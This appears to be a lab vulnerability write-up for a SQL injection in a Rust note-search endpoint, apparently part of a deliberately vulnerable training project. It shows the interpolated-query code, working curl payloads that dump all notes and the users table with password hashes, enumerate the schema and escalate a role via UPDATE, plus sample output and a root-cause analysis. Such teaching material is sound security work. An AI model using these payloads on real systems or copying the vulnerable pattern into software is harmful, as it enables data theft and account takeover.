# V10 — SQL Injection

| Field              | Value                                                    |
|--------------------|----------------------------------------------------------|
| **ID**             | V10                                                      |
| **Title**          | SQL Injection in Note Search                             |
| **OWASP Mapping**  | Classic SQL Injection (beyond OWASP API Top 10)          |
| **Affected Endpoint(s)** | `GET /notes/search?q=`                             |
| **Severity**       | Critical (CVSS 9.8)                                      |

---

## Description

The search endpoint constructs a SQL query by directly interpolating the
user-supplied `q` query parameter into the SQL string using Rust's `format!()`
macro. This is a textbook SQL injection vulnerability: an attacker can break
out of the `LIKE` clause and execute arbitrary SQL, including `UNION SELECT`
to read any table, dump password hashes, or modify/delete data.

---

## Vulnerable Code Pattern

```rust
// crates/api-vulnerable/src/handlers/notes.rs

use sqlx::PgPool;

pub async fn search_notes(
    State(pool): State<PgPool>,
    claims: Claims,
    Query(params): Query<SearchRequest>,
) -> Result<Json<Vec<Note>>, AppError> {
    let q = params.q.unwrap_or_default();

    // ⚠️ VULNERABILITY: string interpolation instead of parameterized query
    let query = format!(
        "SELECT * FROM notes WHERE owner_id = '{}' AND title LIKE '%{}%'",
        claims.sub, q
    );

    let notes = sqlx::query_as::<_, Note>(&query)
        .fetch_all(&pool)
        .await?;

    Ok(Json(notes))
}
```

The `format!()` call concatenates user input directly into the SQL string.
There is no escaping, no parameterization, no input validation.

---

## Exploitation Steps

1. **Authenticate** and obtain a JWT token.

2. **Confirm injection** with a tautology:
   ```bash
   curl -s "http://localhost:8080/notes/search?q=' OR '1'='1" \
     -H "Authorization: Bearer $TOKEN" | jq length
   ```
   If the count is higher than expected, injection is confirmed.

3. **Extract all notes from all users** using `UNION SELECT`:
   ```bash
   curl -s -G http://localhost:8080/notes/search \
     --data-urlencode "q=' UNION SELECT id, owner_id, title, body, created_at, updated_at FROM notes --" \
     -H "Authorization: Bearer $TOKEN" | jq .
   ```

4. **Dump the users table** (including password hashes):
   ```bash
   curl -s -G http://localhost:8080/notes/search \
     --data-urlencode "q=' UNION SELECT id, email, password_hash, role, created_at, updated_at FROM users --" \
     -H "Authorization: Bearer $TOKEN" | jq .
   ```

5. **Enumerate database tables** via `information_schema`:
   ```bash
   curl -s -G http://localhost:8080/notes/search \
     --data-urlencode "q=' UNION SELECT table_name::uuid, table_schema, column_name, data_type, '2026-01-01'::timestamptz, '2026-01-01'::timestamptz FROM information_schema.columns --" \
     -H "Authorization: Bearer $TOKEN" | jq .
   ```

6. **Modify data** (if the DB user has write permissions):
   ```bash
   curl -s -G http://localhost:8080/notes/search \
     --data-urlencode "q='; UPDATE users SET role = 'admin' WHERE email = 'eve@lab.local'; --" \
     -H "Authorization: Bearer $TOKEN"
   ```

---

## Expected PoC Output

**Step 4 — users table dump:**
```json
[
  {
    "id": "...",
    "owner_id": "alice@lab.local",
    "title": "sha256$5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8",
    "body": "admin",
    "created_at": "2026-01-01T00:00:00Z",
    "updated_at": "2026-01-01T00:00:00Z"
  },
  {
    "id": "...",
    "owner_id": "eve@lab.local",
    "title": "sha256$5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8",
    "body": "user",
    "created_at": "2026-01-01T00:00:00Z",
    "updated_at": "2026-01-01T00:00:00Z"
  }
]
```

The `title` field contains the password hash, the `body` field contains the
role — column mapping depends on the `UNION` column order.

---

## Root Cause Analysis

1. **String interpolation for SQL** — `format!()` is used instead of
   `sqlx::query!()` or `sqlx::query_as!()` with bind parameters (`$1`, `$2`).
2. **No input sanitization** — the query parameter `q` is passed through
   without any validation or escaping.
3. **Rust type safety bypassed** — `sqlx` supports compile-time checked queries,
   but using the dynamic `query_as::<_, Note>(&query)` variant with a
   runtime-built string defeats this safety entirely.

---

## Impact

| Impact Area             | Detail                                                   |
|-------------------------|----------------------------------------------------------|
| **Full Data Breach**    | Read any table: notes, users (with password hashes), audit_log |
| **Credential Theft**    | Password hashes extracted → offline cracking (see V12)   |
| **Privilege Escalation**| Modify user roles via `UPDATE` statements                |
| **Data Destruction**    | `DROP TABLE`, `DELETE FROM` possible if DB perms allow   |
| **Chained Exploitation**| SQLi + weak hashes (V12) = full account takeover         |

---

## Fix Reference

→ [F10 — SQL Injection Fix](../06-fixes/F10-sqli-fix.md)

---

## Exploit Script Reference

→ `scripts/exploits/e10_sqli.py`
